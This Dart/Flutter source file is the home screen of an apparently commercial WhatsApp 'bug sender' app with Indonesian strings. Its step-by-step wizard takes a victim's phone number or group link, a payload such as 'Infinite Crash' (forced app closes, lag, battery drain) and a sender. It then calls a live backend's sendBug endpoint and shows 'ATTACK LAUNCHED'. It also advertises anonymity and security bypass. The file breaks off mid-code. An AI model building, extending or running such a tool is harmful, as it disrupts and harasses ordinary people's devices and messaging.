import 'dart:convert';
import 'dart:ui';
import 'dart:math' as math;
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:http/http.dart' as http;
import 'package:video_player/video_player.dart';
import 'package:chewie/chewie.dart';
import 'package:font_awesome_flutter/font_awesome_flutter.dart';
import 'contact_page.dart';
import 'profile_page.dart';

const _baseUrl = 'http://hoxtenhafz.jscloud.my.id:2004';

// ═══ PALETTE (sesuai HTML) ═══════════════════════════════════════════════
class _C {
  static const primary       = Color(0xFFFF3B3B);
  static const primaryDark   = Color(0xFF8B1A1A);
  static const accentOrange  = Color(0xFFF97316);
  static const bgMain        = Color(0xFF050505);
  static const bgCard        = Color(0xE0141417); // rgba(20,20,23,0.88)
  static const borderColor   = Color(0xFF27272A);
  static const textWhite     = Color(0xFFFFFFFF);
  static const textMuted     = Color(0xFFA1A1AA);
  static const textFaint     = Color(0xFF71717A);
  static const roleColor     = Color(0xFFFFD700);
  static const green         = Color(0xFF34D399);
  static const greenDark     = Color(0xFF059669);

  static const LinearGradient primaryGrad = LinearGradient(
    colors: [primary, primaryDark],
    begin: Alignment.topLeft,
    end: Alignment.bottomRight,
  );

  static const LinearGradient progressGrad = LinearGradient(
    colors: [primary, green],
    begin: Alignment.centerLeft,
    end: Alignment.centerRight,
  );

  static const LinearGradient greenGrad = LinearGradient(
    colors: [green, greenDark],
    begin: Alignment.topLeft,
    end: Alignment.bottomRight,
  );

  static const LinearGradient orangeGrad = LinearGradient(
    colors: [accentOrange, Color(0xFFC2410C)],
    begin: Alignment.topLeft,
    end: Alignment.bottomRight,
  );
}

Color _roleColor(String role) {
  switch (role.toLowerCase()) {
    case 'owner':     return const Color(0xFFFFD700);
    case 'admin':     return const Color(0xFFFF3B3B);
    case 'moderator': return const Color(0xFF34D399);
    case 'partner':   return const Color(0xFF3B82F6);
    case 'vip':       return const Color(0xFFA855F7);
    case 'reseller':  return const Color(0xFF34D399);
    default:          return _C.roleColor;
  }
}

// ═══ FONT HELPERS ═══════════════════════════════════════════════════════
TextStyle _orbitron({
  double size = 13,
  FontWeight weight = FontWeight.w800,
  Color color = _C.textWhite,
  double spacing = 1.2,
}) => TextStyle(fontFamily: 'Orbitron',
  fontSize: size,
  fontWeight: weight,
  color: color,
  letterSpacing: spacing,
);

TextStyle _mono({
  double size = 10,
  FontWeight weight = FontWeight.w400,
  Color color = _C.textMuted,
  double spacing = 1.5,
}) => TextStyle(fontFamily: 'ShareTechMono',
  fontSize: size,
  fontWeight: weight,
  color: color,
  letterSpacing: spacing,
);

// ═══ PAYLOAD DATA (default info) ════════════════════════════════════════
Map<String, dynamic> _payloadData(String name) {
  final defaults = {
    'Infinite Crash': {
      'desc': 'Mengirim paket loop tak terbatas yang menyebabkan aplikasi target mengalami force close berulang.',
      'effects': ['HP Target Lag Parah', 'Aplikasi Force Close', 'Baterai Cepat Habis', 'RAM Overload'],
    },
    'Ghost Mode': {
      'desc': 'Menyembunyikan identitas pengirim dan meroute serangan melalui server proxy anonim.',
      'effects': ['Anonymous Sender', 'Anti-Banned System', 'Bypass Security', 'No Trace Left'],
    },
  };
  return {
    'desc': defaults[name]?['desc'] ?? 'Payload module for penetration testing target.',
    'effects': defaults[name]?['effects'] ?? ['Target Disruption', 'Service Interruption'],
  };
}

// ═══ HOME PAGE ══════════════════════════════════════════════════════════
class HomePage extends StatefulWidget {
  final String username;
  final String password;
  final String sessionKey;
  final List<Map<String, dynamic>> listBug;
  final String role;
  final String expiredDate;

  const HomePage({
    super.key,
    required this.username,
    required this.password,
    required this.sessionKey,
    required this.listBug,
    required this.role,
    required this.expiredDate,
  });

  @override
  State<HomePage> createState() => _HomePageState();
}

class _HomePageState extends State<HomePage> with TickerProviderStateMixin {
  // ── State ────────────────────────────────────────────────────────────
  int currentStep = 1;
  String _bugMode = 'number';
  String _senderType = 'private';
  String selectedBugId = '';
  bool _isSending = false;
  bool _isHolding = false;
  List<String> _globalSenders = [];
  bool _isLoadingSenders = false;

  // Success overlay data
  String? _succTarget;
  String? _succPayload;
  String? _succSender;

  final targetCtrl = TextEditingController();
  final PageController _bugPageCtrl = PageController(viewportFraction: 0.9);

  // ── Animation Controllers ────────────────────────────────────────────
  late AnimationController _entranceCtrl;
  late Animation<double> _entrance;

  late AnimationController _pulseCtrl;   // Stepper pulse

  late AnimationController _progressCtrl; // Progress bar
  late Animation<double> _progress;

  late AnimationController _stepCtrl;     // Step body transition

  late AnimationController _holdCtrl;     // Fingerprint hold

  late AnimationController _successCtrl;  // Success overlay

  late AnimationController _radarCtrl;    // Radar pulse in success

  late AnimationController _launchCtrl;   // Launch container show/hide

  // ── Video untuk banner ───────────────────────────────────────────────
  late VideoPlayerController _bannerVideoCtrl;
  ChewieController? _bannerChewieCtrl;
  bool _bannerReady = false;

  bool get canAccessGlobalSender {
    final r = widget.role.toLowerCase();
    return r == 'admin' || r == 'moderator' || r == 'tk' || r == 'owner' ||
           r == 'partner' || r == 'reseller' || r == 'member' || r == 'developer';
  }

  @override
  void initState() {
    super.initState();

    if (widget.listBug.isNotEmpty) {
      selectedBugId = widget.listBug[0]['bug_id'];
    }

    _entranceCtrl = AnimationController(
      vsync: this,
      duration: const Duration(milliseconds: 600),
    );
    _entrance = CurvedAnimation(parent: _entranceCtrl, curve: Curves.easeOutCubic);

    _pulseCtrl = AnimationController(
      vsync: this,
      duration: const Duration(seconds: 2),
    )..repeat();

    _progressCtrl = AnimationController(
      vsync: this,
      duration: const Duration(milliseconds: 600),
    );
    _progress = CurvedAnimation(parent: _progressCtrl, curve: Curves.ease);
    _updateProgress();

    _stepCtrl = AnimationController(
      vsync: this,
      duration: const Duration(milliseconds: 400),
    )..forward();

    _holdCtrl = AnimationController(
      vsync: this,
      duration: const Duration(milliseconds: 2000),
    );
    _holdCtrl.addStatusListener((status) {
      if (status == AnimationStatus.completed && !_isSending) {
        _launchAttack();
      }
    });

    _successCtrl = AnimationController(
      vsync: this,
      duration: const Duration(milliseconds: 500),
    );

    _radarCtrl = AnimationController(
      vsync: this,
      duration: const Duration(milliseconds: 1500),
    )..repeat();

    _launchCtrl = AnimationController(
      vsync: this,
      duration: const Duration(milliseconds: 300),
    );

    _entranceCtrl.forward();
    _loadGlobalSenders();

    // ── Video init ────────────────────────────────────────────────────
    _bannerVideoCtrl = VideoPlayerController.asset('assets/videos/hoxten.mp4');
    _bannerVideoCtrl.initialize().then((_) {
      if (!mounted) return;
      _bannerVideoCtrl.setLooping(true);
      _bannerVideoCtrl.setVolume(0);
      _bannerVideoCtrl.play();
      setState(() {
        _bannerReady = true;
        _bannerChewieCtrl = ChewieController(
          videoPlayerController: _bannerVideoCtrl,
          autoPlay: true,
          looping: true,
          showControls: false,
        );
      });
    }).catchError((_) {
      if (mounted) setState(() => _bannerReady = false);
    });
  }

  @override
  void dispose() {
    _entranceCtrl.dispose();
    _pulseCtrl.dispose();
    _progressCtrl.dispose();
    _stepCtrl.dispose();
    _holdCtrl.dispose();
    _successCtrl.dispose();
    _radarCtrl.dispose();
    _launchCtrl.dispose();
    targetCtrl.dispose();
    _bugPageCtrl.dispose();
    _bannerVideoCtrl.dispose();
    _bannerChewieCtrl?.dispose();
    super.dispose();
  }

  // ── API: Load Global Senders ─────────────────────────────────────────
  Future<void> _loadGlobalSenders() async {
    setState(() => _isLoadingSenders = true);
    try {
      final res = await http.get(Uri.parse(
        '$_baseUrl/getActiveSenders?key=${widget.sessionKey}',
      )).timeout(const Duration(seconds: 10));
      final data = jsonDecode(res.body);
      if (data['valid'] == true && data['senders'] != null) {
        if (mounted) setState(() => _globalSenders = List<String>.from(data['senders']));
      } else {
        if (mounted) setState(() => _globalSenders = []);
      }
    } catch (_) {
      if (mounted) setState(() => _globalSenders = []);
    } finally {
      if (mounted) setState(() => _isLoadingSenders = false);
    }
  }

  // ── Progress Bar ─────────────────────────────────────────────────────
  void _updateProgress() {
    double target = 0;
    if (currentStep == 2) target = 0.333;
    if (currentStep == 3) target = 0.666;
    if (currentStep == 4) target = 1.0;
    _progressCtrl.animateTo(target);
  }

  // ── Step Navigation ──────────────────────────────────────────────────
  void _goToStep(int step) {
    setState(() => currentStep = step);
    _updateProgress();
    _stepCtrl.forward(from: 0);
    if (step < 4) {
      _launchCtrl.reverse();
    }
    HapticFeedback.selectionClick();
  }

  // ── Step 1: Save Target ──────────────────────────────────────────────
  void _saveTarget() {
    final rawInput = targetCtrl.text.trim();
    if (rawInput.isEmpty) {
      _showAlertModal('SYSTEM ERROR', 'Target destination cannot be empty!');
      HapticFeedback.heavyImpact();
      return;
    }
    if (_bugMode == 'number') {
      if (formatPhone(rawInput) == null) {
        _showAlertModal('SYSTEM ERROR',
            'Use international format.\nExample: +62812xxxxxxxx');
        HapticFeedback.heavyImpact();
        return;
      }
    } else {
      if (!isValidGroupLink(rawInput)) {
        _showAlertModal('SYSTEM ERROR',
            'Invalid group link!\nExample: https://chat.whatsapp.com/XXX');
        HapticFeedback.heavyImpact();
        return;
      }
    }
    HapticFeedback.mediumImpact();
    _goToStep(2);
  }

  // ── Step 2: Confirm Payload ──────────────────────────────────────────
  void _confirmPayload() {
    HapticFeedback.mediumImpact();
    _goToStep(3);
  }

  // ── Step 3: Confirm Sender ───────────────────────────────────────────
  void _confirmSender() {
    if (_senderType == 'global' && !canAccessGlobalSender) {
      _showAlertModal('ACCESS DENIED', 'Sender Global is only for Admin!');
      HapticFeedback.heavyImpact();
      return;
    }
    HapticFeedback.mediumImpact();
    _goToStep(4);
    // Show fingerprint launcher
    Future.delayed(const Duration(milliseconds: 400), () {
      _launchCtrl.forward();
    });
  }

  // ── Step 4: Launch Attack (fingerprint hold complete) ────────────────
  Future<void> _launchAttack() async {
    setState(() => _isSending = true);
    HapticFeedback.heavyImpact();

    final rawInput = targetCtrl.text.trim();
    final key = widget.sessionKey;

    try {
      final encodedTarget = Uri.encodeComponent(rawInput);
      final url = Uri.parse(
        '$_baseUrl/sendBug'
        '?key=$key'
        '&target=$encodedTarget'
        '&bug=$selectedBugId'
        '${_senderType == 'global' ? '&senderMode=global' : ''}',
      );

      final res = await http.get(url).timeout(const Duration(seconds: 15));
      final data = jsonDecode(res.body);

      await Future.delayed(const Duration(milliseconds: 500));

      if (data['valid'] == false) {
        _showAlertModal('SYSTEM ERROR', 'Session key tidak valid. Silakan login ulang.');
      } else if (data['cooldown'] == true) {
        final wait = data['wait'] ?? 0;
        _showAlertModal('COOLDOWN', 'Cooldown aktif! Tunggu $wait detik lagi.');
      } else if (data['sended'] == true) {
        final label = _bugMode == 'group' ? 'Group Target' : rawInput;
        _succTarget = label;
        _succPayload = widget.listBug.firstWhere(
          (b) => b['bug_id'] == selectedBugId,
          orElse: () => {'bug_name': 'Unknown'},
        )['bug_name'];
        _succSender = _senderType.toUpperCase();
        _showSuccessOverlay();
        targetCtrl.clear();
      } else {
        _showAlertModal('SYSTEM ERROR', 'Gagal mengirim. Server sedang maintenance.');
      }
    } on Exception catch (e) {
      if (e.toString().contains('TimeoutException')) {
        _showAlertModal('SYSTEM ERROR', 'Request timeout. Periksa koneksi internet.');
      } else {
        _showAlertModal('SYSTEM ERROR', 'Koneksi error. Periksa jaringan dan coba lagi.');
      }
    } finally {
      if (mounted) setState(() => _isSending = false);
      _holdCtrl.reset();
    }
  }

  // ── Validation Helpers ───────────────────────────────────────────────
  String? formatPhone(String s) {
    final c = s.replaceAll(RegExp(r'[^\d+]'), '');
    return (c.startsWith('+') && c.length >= 8) ? c : null;
  }

  bool isValidGroupLink(String s) =>
      s.startsWith('https://') && s.contains('chat.whatsapp.com');

  // ── Reset Wizard ─────────────────────────────────────────────────────
  void _resetWizard() {
    setState(() {
      _bugMode = 'number';
      _senderType = 'private';
      if (widget.listBug.isNotEmpty) {
        selectedBugId = widget.listBug[0]['bug_id'];
      }
      _holdCtrl.reset();
    });
    targetCtrl.clear();
    _launchCtrl.reverse();
    _goToStep(1);
    HapticFeedback.lightImpact();
  }

  // ── Alert Modal ──────────────────────────────────────────────────────
  void _showAlertModal(String title, String msg) {
    showGeneralDialog(
      context: context,
      barrierDismissible: true,
      barrierLabel: '',
      barrierColor: Colors.black.withOpacity(0.85),
      transitionDuration: const Duration(milliseconds: 300),
      transitionBuilder: (_, anim, __, child) {
        final scale = CurvedAnimation(parent: anim, curve: Curves.easeOutBack);
        return FadeTransition(
          opacity: anim,
          child: ScaleTransition(scale: scale, child: child),
        );
      },
      pageBuilder: (ctx, _, __) {
        return Material(
          color: Colors.transparent,
          child: Center(
            child: Container(
              width: MediaQuery.of(ctx).size.width * 0.82,
              padding: const EdgeInsets.all(24),
              decoration: BoxDecoration(
                color: _C.bgCard,
                borderRadius: BorderRadius.circular(16),
                border: Border.all(color: _C.borderColor, width: 1),
                boxShadow: [BoxShadow(color: Colors.black.withOpacity(0.8), blurRadius: 40)],
              ),
              child: Column(
                mainAxisSize: MainAxisSize.min,
                children: [
                  Container(
                    width: 52, height: 52,
                    decoration: BoxDecoration(
                      shape: BoxShape.circle,
                      color: _C.primary.withOpacity(0.15),
                      border: Border.all(color: _C.primary.withOpacity(0.4), width: 1),
                    ),
                    child: Icon(Icons.warning_amber_rounded, color: _C.primary, size: 28),
                  ),
                  const SizedBox(height: 14),
                  Text(title, style: _orbitron(size: 16)),
                  const SizedBox(height: 8),
                  Text(msg, textAlign: TextAlign.center,
                      style: _orbitron(size: 13, color: _C.textMuted, weight: FontWeight.w400)),
                  const SizedBox(height: 20),
                  SizedBox(
                    width: double.infinity,
                    height: 44,
                    child: _buildModalButton(
                      label: 'ACKNOWLEDGE',
                      gradient: _C.primaryGrad,
                      onTap: () {
                        Navigator.pop(ctx);
                        HapticFeedback.selectionClick();
                      },
                    ),
                  ),
                ],
              ),
            ),
          ),
        );
      },
    );
  }

  // ── Payload Info Modal ───────────────────────────────────────────────
  void _showPayloadInfoModal(Map<String, dynamic> bug) {
    final name = bug['bug_name'] ?? 'Unknown';
    final data = _payloadData(name);
    HapticFeedback.mediumImpact();

    showGeneralDialog(
      context: context,
      barrierDismissible: true,
      barrierLabel: '',
      barrierColor: Colors.black.withOpacity(0.85),
      transitionDuration: const Duration(milliseconds: 300),
      transitionBuilder: (_, anim, __, child) {
        final scale = CurvedAnimation(parent: anim, curve: Curves.easeOutBack);
        return FadeTransition(opacity: anim, child: ScaleTransition(scale: scale, child: child));
      },
      pageBuilder: (ctx, _, __) {
        return Material(
          color: Colors.transparent,
          child: Center(
            child: Container(
              width: MediaQuery.of(ctx).size.width * 0.82,
              padding: const EdgeInsets.all(24),
              decoration: BoxDecoration(
                color: _C.bgCard,
                borderRadius: BorderRadius.circular(16),
                border: Border.all(color: _C.borderColor, width: 1),
                boxShadow: [BoxShadow(color: Colors.black.withOpacity(0.8), blurRadius: 40)],
              ),
              child: Column(
                mainAxisSize: MainAxisSize.min,
                children: [
                  Container(
                    width: 52, height: 52,
                    decoration: BoxDecoration(
                      shape: BoxShape.circle,
                      color: _C.accentOrange.withOpacity(0.15),
                      border: Border.all(color: _C.accentOrange.withOpacity(0.4), width: 1),
                    ),
                    child: Icon(Icons.coronavirus_rounded, color: _C.accentOrange, size: 28),
                  ),
                  const SizedBox(height: 14),
                  Text(name.toUpperCase(), style: _orbitron(size: 16)),
                  const SizedBox(height: 8),
                  Text(data['desc'], textAlign: TextAlign.center,
                      style: _orbitron(size: 13, color: _C.textMuted, weight: FontWeight.w400)),
                  const SizedBox(height: 15),
                  Container(
                    width: double.infinity,
                    padding: const EdgeInsets.all(12),
                    decoration: BoxDecoration(
                      color: Colors.black.withOpacity(0.3),
                      borderRadius: BorderRadius.circular(10),
                      border: Border.all(color: _C.borderColor, width: 1),
                    ),
                    child: Column(
                      children: (data['effects'] as List).map<Widget>((ef) => Padding(
                        padding: const EdgeInsets.only(bottom: 8),
                        child: Row(
                          children: [
                            Icon(Icons.check_circle, color: _C.primary, size: 12),
                            const SizedBox(width: 10),
                            Text(ef.toString(), style: _mono(size: 12, color: _C.textMuted)),
                          ],
                        ),
                      )).toList()..last = Padding(
                        padding: EdgeInsets.zero,
                        child: Row(
                          children: [
                            Icon(Icons.check_circle, color: _C.primary, size: 12),
                            const SizedBox(width: 10),
                            Text((data['effects'] as List).last.toString(),
                                style: _mono(size: 12, color: _C.textMuted)),
                          ],
                        ),
                      ),
                    ),
                  ),
                  const SizedBox(height: 20),
                  SizedBox(
                    width: double.infinity,
                    height: 44,
                    child: _buildModalButton(
                      label: 'GOT IT',
                      gradient: _C.orangeGrad,
                      onTap: () {
                        Navigator.pop(ctx);
                        HapticFeedback.selectionClick();
                      },
                    ),
                  ),
                ],
              ),
            ),
          ),
        );
      },
    );
  }

  // ── Success Overlay ──────────────────────────────────────────────────
  void _showSuccessOverlay() {
    _successCtrl.forward(from: 0);
    HapticFeedback.mediumImpact();

    showGeneralDialog(
      context: context,
      barrierDismissible: false,
      barrierLabel: '',
      barrierColor: Colors.black.withOpacity(0.9),
      transitionDuration: const Duration(milliseconds: 500),
      transitionBuilder: (_, anim, __, child) {
        final curved = CurvedAnimation(parent: anim, curve: Curves.easeOutBack);
        return FadeTransition(
          opacity: anim,
          child: ScaleTransition(scale: curved, child: child),
        );
      },
      pageBuilder: (ctx, _, __) {
        return Material(
          color: Colors.transparent,
          child: Center(
            child: Container(
              width: MediaQuery.of(ctx).size.width * 0.85,
              padding: const EdgeInsets.all(28),
              decoration: BoxDecoration(
                color: _C.bgCard,
                borderRadius: BorderRadius.circular(20),
                border: Border.all(color: _C.green.withOpacity(0.4), width: 1.5),
                boxShadow: [BoxShadow(color: _C.green.withOpacity(0.2), blurRadius: 50)],
              ),
              child: Column(
                mainAxisSize: MainAxisSize.min,
                children: [
                  // Radar circle with pulse
                  SizedBox(
                    width: 80, height: 80,
                    child: Stack(
                      alignment: Alignment.center,
                      children: [
                        AnimatedBuilder(
                          animation: _radarCtrl,
                          builder: (_, __) {
                            return CustomPaint(
                              size: const Size(100, 100),
                              painter: _RadarPulsePainter(_radarCtrl.value),
                            );
                          },
                        ),
                        Container(
                          width: 80, height: 80,
                          decoration: BoxDecoration(
                            shape: BoxShape.circle,
                            color: _C.green.withOpacity(0.1),
                            border: Border.all(color: _C.green, width: 2),
                            boxShadow: [
                              BoxShadow(color: _C.green.withOpacity(0.4), blurRadius: 30),
                              BoxShadow(color: _C.green.withOpacity(0.1), blurRadius: 20, spreadRadius: -5),
                            ],
                          ),
                          child: Icon(Icons.check, color: _C.green, size: 36),
                        ),
                      ],
                    ),
                  ),
                  const SizedBox(height: 20),
                  Text('ATTACK LAUNCHED', style: _orbitron(size: 20, weight: FontWeight.w900)),
                  const SizedBox(height: 6),
                  Text('Payload successfully injected to target.',
                      style: _mono(size: 12, color: _C.textMuted)),
                  const SizedBox(height: 20),
                  // Details box
                  Container(
                    width: double.infinity,
                    padding: const EdgeInsets.all(14),
                    decoration: BoxDecoration(
                      color: Colors.black.withOpacity(0.4),
                      borderRadius: BorderRadius.circular(12),
                      border: Border.all(color: _C.borderColor, width: 1),
                    ),
                    child: Column(
                      children: [
                        _detailRow('TARGET', _succTarget ?? '-', _C.green),
                        const SizedBox(height: 10),
                        _detailRow('PAYLOAD', _succPayload ?? '-', _C.green),
                        const SizedBox(height: 10),
                        _detailRow('SENDER', _succSender ?? '-', _C.green),
                        const SizedBox(height: 10),
                        _detailRow('STATUS', 'SUCCESS', _C.green),
                      ],
                    ),
                  ),
                  const SizedBox(height: 20),
                  SizedBox(
                    width: double.infinity,
                    height: 46,
                    child: _buildModalButton(
                      label: 'DONE',
                      gradient: _C.greenGrad,
                      onTap: () {
                        Navigator.pop(ctx);
                        _resetWizard();
                        HapticFeedback.selectionClick();
                      },
                    ),
                  ),
                ],
              ),
            ),
          ),
        );
      },
    );
  }

  Widget _detailRow(String label, String value, Color valColor) {
    return Row(
      mainAxisAlignment: MainAxisAlignment.spaceBetween,
      children: [
        Text(label, style: _mono(size: 11, color: _C.textFaint)),
        Flexible(
          child: Text(value,
            style: _orbitron(size: 11, color: valColor, weight: FontWeight.w700),
            textAlign: TextAlign.right,
            overflow: TextOverflow.ellipsis,
            maxLines: 1,
          ),
        ),
      ],
    );
  }

  // ═══ BUILD ═══════════════════════════════════════════════════════════
  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: _C.bgMain,
      body: Stack(
        children: [
          // ── Layer 1: Diamond Pattern Background ─────────────────────
          Positioned.fill(
            child: CustomPaint(painter: _DiamondPatternPainter()),
          ),

          // ── Layer 2: Red Glow at Top ────────────────────────────────
          Positioned(
            top: 0, left: 0, right: 0,
            height: 400,
            child: Container(
              decoration: BoxDecoration(
                gradient: RadialGradient(
                  center: Alignment.topCenter,
                  radius: 0.8,
                  colors: [
                    const Color(0x4D8B0000),
                    Colors.transparent,
                  ],
                ),
              ),
            ),
          ),

          // ── Layer 3: Main Content (Header + Banner fixed at top) ───
          SafeArea(
            child: FadeTransition(
              opacity: _entrance,
              child: SlideTransition(
                position: Tween<Offset>(
                  begin: const Offset(0, 0.05),
                  end: Offset.zero,
                ).animate(_entrance),
                child: Column(
                  children: [
                    // Full-width Page Header
                    _buildHeaderBar(),
                    // Full-width Top Banner (video background)
                    _buildTopBanner(),
                    // Scrollable Content
                    Expanded(
                      child: SingleChildScrollView(
                        physics: const BouncingScrollPhysics(),
                        padding: const EdgeInsets.fromLTRB(16, 16, 16, 40),
                        child: Column(
                          children: [
                            // Configuration Card
                            _buildConfigCard(),

                            // Launch Button
                            AnimatedBuilder(
                              animation: _launchCtrl,
                              builder: (_, __) {
                                return SizeTransition(
                                  sizeFactor: _launchCtrl,
                                  axisAlignment: 0,
                                  child: FadeTransition(
                                    opacity: _launchCtrl,
                                    child: Padding(
                                      padding: const EdgeInsets.only(top: 24),
                                      child: _buildFingerprintScanner(),
                                    ),
                                  ),
                                );
                              },
                            ),
                          ],
                        ),
                      ),
                    ),
                  ],
                ),
              ),
            ),
          ),
        ],
      ),
    );
  }

  // ═══ TOP BANNER ═══════════════════════════════════════════════════════
  // ═══ PAGE HEADER BAR (samain kaya DashboardPage) ═══════════════════════
  Widget _buildHeaderBar() {
    return Container(
      padding: const EdgeInsets.only(top: 12, left: 16, right: 16, bottom: 4),
      child: Row(
        children: [
          // Drawer Button (titik dua kecil)
          GestureDetector(
            onTap: () => Scaffold.of(context).openDrawer(),
            child: Container(
              width: 40,
              height: 40,
              decoration: BoxDecoration(
                color: _C.bgCard,
                borderRadius: BorderRadius.circular(10),
                border: Border.all(color: _C.borderColor),
              ),
              child: Column(
                mainAxisAlignment: MainAxisAlignment.center,
                children: [
                  Container(width: 4, height: 4, color: _C.textMuted, margin: const EdgeInsets.only(bottom: 3)),
                  Container(width: 4, height: 4, color: _C.textMuted),
                ],
              ),
            ),
          ),
          const SizedBox(width: 10),
          // Logo / Brand (core.gif)
          Expanded(
            child: Container(
              height: 40,
              decoration: BoxDecoration(
                borderRadius: BorderRadius.circular(10),
                border: Border.all(color: _C.borderColor),
                boxShadow: [
                  BoxShadow(color: Colors.black.withOpacity(0.3), blurRadius: 12, offset: const Offset(0, 4)),
                ],
                image: const DecorationImage(
                  image: AssetImage('assets/videos/core.gif'),
                  fit: BoxFit.cover,
                ),
              ),
            ),
          ),
          const SizedBox(width: 8),
          // Contact Button (headset)
          Container(
            width: 40,
            height: 40,
            decoration: BoxDecoration(
              color: _C.bgCard,
              shape: BoxShape.circle,
              border: Border.all(color: _C.borderColor),
            ),
            child: IconButton(
              padding: EdgeInsets.zero,
              icon: Icon(Icons.headset_mic_outlined, color: _C.textMuted, size: 18),
              onPressed: () => Navigator.push(
                context,
                MaterialPageRoute(builder: (_) => const ContactPage()),
              ),
            ),
          ),
          const SizedBox(width: 8),
          // Profile Button (user circle)
          Container(
            width: 40,
            height: 40,
            decoration: BoxDecoration(
              color: _C.bgCard,
              shape: BoxShape.circle,
              border: Border.all(color: _C.borderColor),
            ),
            child: IconButton(
              padding: EdgeInsets.zero,
              icon: Icon(FontAwesomeIcons.userCircle, size: 18, color: _C.textMuted),
              onPressed: () => Navigator.push(
                context,
                MaterialPageRoute(
                  builder: (_) => ProfilePage(
                    username: widget.username,
                    password: widget.password,
                    role: widget.role,
                    expiredDate: widget.expiredDate,
                    sessionKey: widget.sessionKey,
                  ),
                ),
              ),
            ),
          ),
        ],
      ),
    );
  }

  Widget _buildTopBanner() {
    final rColor = _roleColor(widget.role);
    return Container(
      width: double.infinity,
      height: 240,
      decoration: BoxDecoration(
        color: _C.bgMain,
        border: Border(bottom: BorderSide(color: _C.borderColor, width: 1)),
      ),
      child: Stack(
        children: [
          // Video Background
          Positioned.fill(
            child: _buildBannerVideo(),
          ),

          // Bottom Gradient Overlay + Content
          Positioned(
            bottom: 0, left: 0, right: 0,
            child: Container(
              padding: const EdgeInsets.all(16),
              decoration: BoxDecoration(
                gradient: LinearGradient(
                  begin: Alignment.bottomCenter,
                  end: Alignment.topCenter,
                  colors: [
                    Colors.black.withOpacity(0.95),
                    Colors.black.withOpacity(0.6),
                    Colors.transparent,
                  ],
                  stops: [0.1, 0.6, 1.0],
                ),
              ),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                mainAxisSize: MainAxisSize.min,
                children: [
                  Row(
                    children: [
                      // Avatar
                      Container(
                        width: 48, height: 48,
                        decoration: BoxDecoration(
                          shape: BoxShape.circle,
                          gradient: _C.primaryGrad,
                          border: Border.all(color: _C.primary, width: 2),
                          boxShadow: [BoxShadow(color: _C.primary.withOpacity(0.4), blurRadius: 12)],
                        ),
                        child: const Icon(Icons.person, color: _C.textWhite, size: 20),
                      ),
                      const SizedBox(width: 12),
                      // User Info
                      Expanded(
                        child: Column(
                          crossAxisAlignment: CrossAxisAlignment.start,
                          children: [
                            Text(widget.username,
                              style: _orbitron(size: 15, weight: FontWeight.w800, spacing: 0.5)),
                            const SizedBox(height: 5),
                            Row(
                              children: [
                                _buildTag(widget.role.toUpperCase(), _C.roleColor),
                                const SizedBox(width: 6),
                                _buildTag('SECURE', _C.green),
                              ],
                            ),
                          ],
                        ),
                      ),
                    ],
                  ),
                  const SizedBox(height: 12),
                  Container(
                    padding: const EdgeInsets.only(top: 10),
                    decoration: BoxDecoration(
                      border: Border(top: BorderSide(color: Colors.white.withOpacity(0.1), width: 1)),
                    ),
                    child: Row(
                      children: [
                        Icon(Icons.access_time_rounded, color: _C.primary, size: 12),
                        const SizedBox(width: 6),
                        Text('EXPIRED: ${widget.expiredDate}',
                          style: _mono(size: 11, color: _C.textMuted)),
                      ],
                    ),
                  ),
                ],
              ),
            ),
          ),
        ],
      ),
    );
  }

  Widget _buildBannerVideo() {
    if (_bannerReady && _bannerChewieCtrl != null) {
      return ColorFiltered(
        colorFilter: ColorFilter.mode(Colors.black.withOpacity(0.35), BlendMode.darken),
        child: FittedBox(
          fit: BoxFit.cover,
          child: SizedBox(
            width: _bannerVideoCtrl.value.size.width,
            height: _bannerVideoCtrl.value.size.height,
            child: Chewie(controller: _bannerChewieCtrl!),
          ),
        ),
      );
    }
    return Container(
      color: Colors.black,
      child: Center(
        child: Column(
          mainAxisAlignment: MainAxisAlignment.center,
          children: [
            const _DotsLoader(),
            const SizedBox(height: 8),
            Text('Loading...', style: _mono(size: 12, color: _C.textFaint)),
          ],
        ),
      ),
    );
  }

  Widget _buildTag(String text, Color color) {
    return ClipRRect(
      borderRadius: BorderRadius.circular(6),
      child: BackdropFilter(
        filter: ImageFilter.blur(sigmaX: 4, sigmaY: 4),
        child: Container(
          padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 3),
          decoration: BoxDecoration(
            color: color.withOpacity(0.2),
            borderRadius: BorderRadius.circular(6),
            border: Border.all(color: color.withOpacity(0.6), width: 0.5),
          ),
          child: Text(text,
            style: _orbitron(size: 8, color: color, weight: FontWeight.w800, spacing: 0.8)),
        ),
      ),
    );
  }

  // ═══ CONFIGURATION CARD ═══════════════════════════════════════════════
  Widget _buildConfigCard() {
    return Container(
      width: double.infinity,
      padding: const EdgeInsets.all(16),
      decoration: BoxDecoration(
        color: _C.bgCard,
        borderRadius: BorderRadius.circular(18),
        border: Border.all(color: _C.borderColor, width: 1),
        boxShadow: [BoxShadow(color: Colors.black.withOpacity(0.4), blurRadius: 25, offset: const Offset(0, 10))],
      ),
      child: Column(
        crossAxisAlignment: CrossAxisAlignment.start,
        children: [
          // Wizard Header
          Row(
            children: [
              Container(
                width: 4, height: 16,
                decoration: BoxDecoration(
                  color: _C.primary,
                  borderRadius: BorderRadius.circular(2),
                  boxShadow: [BoxShadow(color: _C.primary.withOpacity(0.5), blurRadius: 8)],
                ),
              ),
              const SizedBox(width: 10),
              Text('CONFIGURATION SEQUENCE', style: _orbitron(size: 13, spacing: 1.2)),
            ],
          ),
          Divider(color: _C.borderColor, height: 30),

          // Stepper
          _buildStepper(),
          const SizedBox(height: 16),

          // Progress Bar
          _buildProgressBar(),
          const SizedBox(height: 24),

          // Step Body
          AnimatedSwitcher(
            duration: const Duration(milliseconds: 400),
            switchInCurve: Curves.easeOut,
            switchOutCurve: Curves.easeIn,
            transitionBuilder: (child, animation) {
              return FadeTransition(
                opacity: animation,
                child: SlideTransition(
                  position: Tween<Offset>(
                    begin: const Offset(0, 0.1),
                    end: Offset.zero,
                  ).animate(animation),
                  child: child,
                ),
              );
            },
            child: KeyedSubtree(
              key: ValueKey(currentStep),
              child: _buildStepBody(),
            ),
          ),
        ],
      ),
    );
  }

  // ═══ STEPPER ═════════════════════════════════════════════════════════
  Widget _buildStepper() {
    return LayoutBuilder(
      builder: (context, constraints) {
        final w = constraints.maxWidth;
        return SizedBox(
          height: 90,
          child: ClipRect(
            child: Stack(
              children: [
                // Track
                TweenAnimationBuilder<double>(
                  tween: Tween(begin: 0, end: (currentStep - 1).toDouble()),
